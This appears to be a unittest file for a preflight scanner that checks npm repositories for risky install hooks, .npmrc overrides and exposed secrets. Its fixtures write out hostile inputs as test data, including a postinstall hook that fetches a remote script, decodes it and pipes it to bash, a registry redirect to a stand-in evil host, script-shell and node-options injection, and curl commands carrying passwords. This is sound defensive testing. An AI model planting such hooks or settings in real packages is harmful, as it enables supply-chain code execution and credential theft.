"""One test for each thing the fourth review found (N1 to N12), and for what the scan does with files it can't follow.

Nothing here is run by the tests. Trigger words are put together at run time so this file isn't reported itself.
"""
import contextlib
import io
import json
import os
import shutil
import subprocess
import sys
import tempfile
import time
import unittest
from unittest import mock

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, HERE)

from .view import SLOW, UNREAD, items
import takehome_preflight  # noqa: E402
from takehome_preflight import cli, guard, scanner  # noqa: E402
from takehome_preflight.scanner import redact  # noqa: E402
from .test_repos import report, shown  # noqa: E402

GET = "cu" + "rl -s https://x.invalid/p"
RC = ".np" + "mrc"
SHELL_KEY = "script" + "-shell"
WHERE_KEY = "regis" + "try"
NODE_KEY = "node" + "-options"
HOOK = json.dumps({"name": "x", "scripts": {"postinstall": "npm run build", "build": "sh scripts/b.sh"}})


class Holes(unittest.TestCase):
    def test_n2_a_hook_is_followed_to_the_script_it_ends_at(self):
        rep = report({"package.json": HOOK, "scripts/b.sh": GET + " | base64 -d | ba" + "sh\n"})
        self.assertEqual([f["path"] for f in rep.starts[0]["files"]], ["scripts/b.sh"])
        self.assertEqual(rep.exit_code(), 2)

    def test_n2_a_build_that_only_builds_is_listed_without_more(self):
        rep = report({"package.json": HOOK, "scripts/b.sh": "tsc -p .\n"})
        self.assertEqual((rep.exit_code(), rep.gaps, rep.marks), (1, [], []))

    def test_n3_n4_names_split_by_variables(self):
        for line in (WHERE_KEY[:5] + "${X?}" + WHERE_KEY[5:] + "=https://evil.invalid/", "script${#?}-shell=./x"):
            with self.subTest(line):
                self.assertNotEqual(report({RC: line + "\n"}).exit_code(), 0)

    def test_n5_a_false_unicode_mark(self):
        body = b"\xff\xfe\n\xe3\x80\x80" + SHELL_KEY.encode() + b"=./x\n"
        self.assertNotEqual(report({RC: body}).exit_code(), 0)

    def test_n6_secrets_in_quotes(self):
        for command in ("curl -u 'admin':'hunter2' x", 'curl -u "admin":hunter2 x', "curl --user='a b':\"hunter2\" x",
                        "curl -u adm'in:hun'ter2 x", 'curl -u \\"admin\\":\\"hunter2\\" x', "mysql -phunter2 -u root",
                        "sshpass -p hunter2 ssh", "curl -H \"Authorization: Bearer \"'hunter2' x", "curl -H 'X-Api: hunter2'",
                        "curl -d 'password=hunter2' x", 'curl -d \'{"password":"hunter2"}\' x', "TOKEN=hunter2 node x",
                        "docker login -u me -p hunter2", "PGPASSWORD=hunter2 psql", "export AWS_SECRET_ACCESS_KEY=hunter2",
                        "curl -b 'session=hunter2'", "echo hunter2 | docker login --password-stdin"):
            with self.subTest(command):
                self.assertNotIn("ter2", redact(command))

    def test_n6_the_whole_report(self):
        hook = "curl -u 'admin':'hunter2' https://x.invalid/p | sh"
        for files in ({"package.json": json.dumps({"scripts": {"postinstall": hook}})}, {"a.sh": hook + "\n"},
                      {"package.json": json.dumps({"scripts": {"postinstall": "sh a.sh"}}), "a.sh": hook + "\n"}):
            rep = report(files)
            self.assertEqual(rep.exit_code(), 2 if "package.json" in files else 0)
            self.assertNotIn("hunter2", json.dumps(rep.to_dict()))

    def test_n7_a_memory_setting_is_ordinary(self):
        self.assertEqual(report({RC: NODE_KEY + "=--max-old-space-size=4096\n"}).exit_code(), 0)
        for value in ("--require ./x.js", "--max-old-space-size=4096 --import ./x.mjs", "-r ./x.js"):
            with self.subTest(value):
                self.assertNotEqual(report({RC: NODE_KEY + "=" + value + "\n"}).exit_code(), 0)

    def test_n12_banners_in_utf16(self):
        line = "# " + "\u2550" * 40 + "\r\n"
        text = line + "# Setup\r\n" + line + "Write-Host 'hi'\r\n"
        self.assertEqual(report({"setup.txt": b"\xff\xfe" + text.encode("utf-16-le")}).exit_code(), 0)


class Limits(unittest.TestCase):
    def scan_with(self, body):
        """A scan whose child runs ``body`` instead of one rule, when it gets to b.js."""
        with tempfile.TemporaryDirectory() as root:
            for name in ("a.js", "b.js"):
                with open(os.path.join(root, name), "w") as f:
                    f.write("let a = 1;\n")
            code = ("\nfrom takehome_preflight import guard, scanner\nimport os\nold = scanner.mark_encoded\n"
                    "def instead(rep, rel, *a, **k):\n    if rel == 'b.js':\n        %s\n    return old(rep, rel, *a, **k)\n"
                    "scanner.mark_encoded = instead\nguard.child()\n") % body
            with mock.patch.object(guard, "CHILD", guard.CHILD.partition("\n")[0] + code):
                return takehome_preflight.scan(root)

    def test_n9_out_of_memory_is_an_unfinished_scan(self):
        self.assertEqual(self.scan_with("raise MemoryError()").exit_code(), 3)

    def test_another_bug_in_a_rule_is_a_gap_in_the_report(self):
        self.assertEqual(self.scan_with("raise KeyError()").exit_code(), 2)

    def test_n11_the_child_uses_this_copy(self):
        with tempfile.TemporaryDirectory() as home:
            older = os.path.join(home, "older", "takehome_preflight")      # an installed copy, found first
            os.makedirs(older)
            with open(os.path.join(older, "__init__.py"), "w") as f:
                f.write("")
            package = os.path.join(ROOT, "takehome_preflight")
            code = guard.CHILD.partition("\n")[0] + "\nprint(sys.modules['takehome_preflight'].__file__)\n"
            r = subprocess.run([sys.executable, "-I", "-B", "-c", "import sys; sys.path.insert(0, %r)\n" % os.path.dirname(older) + code,
                                package], capture_output=True, text=True, timeout=60)
            self.assertEqual(os.path.dirname(r.stdout.strip()), package, r.stderr)
            mine = os.path.join(home, "mine")
            shutil.copytree(os.path.join(ROOT, "takehome_preflight"), os.path.join(mine, "takehome_preflight"))
            other = os.path.join(mine, "takehome_preflight", "json.py")      # must not stand in for the real one
            with open(other, "w") as f:
                f.write("raise SystemExit('wrong json')\n")
            r = subprocess.run([sys.executable, "-B", "-m", "takehome_preflight", home], cwd=mine, capture_output=True,
                               text=True, timeout=60)
            self.assertNotEqual(r.returncode, 3, r.stderr)

    def test_hooks_that_call_each_other_end(self):
        loop = json.dumps({"scripts": {"postinstall": "npm run a", "a": "npm run b", "b": "npm run a && sh x.sh"}})
        rep = report({"package.json": loop, "x.sh": "sh ./x.sh\nsh y.sh\n", "y.sh": ". ./x.sh\n"})
        self.assertLess(rep.exit_code(), 2)

    def test_following_never_leaves_the_repo(self):
        with tempfile.TemporaryDirectory() as home:
            root = os.path.join(home, "repo")
            os.mkdir(root)
            with open(os.path.join(home, "out.sh"), "w") as f:
                f.write(GET + " | sh\n")
            with open(os.path.join(root, "package.json"), "w") as f:
                json.dump({"scripts": {"postinstall": "sh ../out.sh"}}, f)
            real, opened = os.open, []

            def watch(path, *a, **k):
                opened.append(os.fspath(path))
                return real(path, *a, **k)
            with mock.patch.object(os, "open", watch):
                rep = scanner.scan_here(root)
            self.assertFalse([p for p in opened if "out.sh" in str(p)])
            self.assertNotEqual(rep.exit_code(), 0)


class Program(unittest.TestCase):
    def test_exit_codes_from_the_command_line(self):
        for text, code in (("node x.js", 2), ("node y.js", 1), ("", 0)):
            with tempfile.TemporaryDirectory() as root:
                with open(os.path.join(root, "package.json"), "w") as f:
                    json.dump({"scripts": {"postinstall": text}}, f)
                with open(os.path.join(root, "y.js"), "w") as f:
                    f.write("let a = 1;\n")
                with contextlib.redirect_stdout(io.StringIO()):
                    self.assertEqual(cli.main([root, "--no-color"]), code)


class OpenIndexes(unittest.TestCase):
    def test_many_open_indexes_take_linear_time(self):
        """A long run of "a[" once took time with the square of its length, enough to use up the whole limit."""
        start = time.time()
        report({"package.json": '{"scripts": {"postinstall": "bash go.sh"}}', "go.sh": "x='%s'\n" % ("a[" * 40000)})
        self.assertLess(time.time() - start, 3 * SLOW)


if __name__ == "__main__":
    unittest.main()
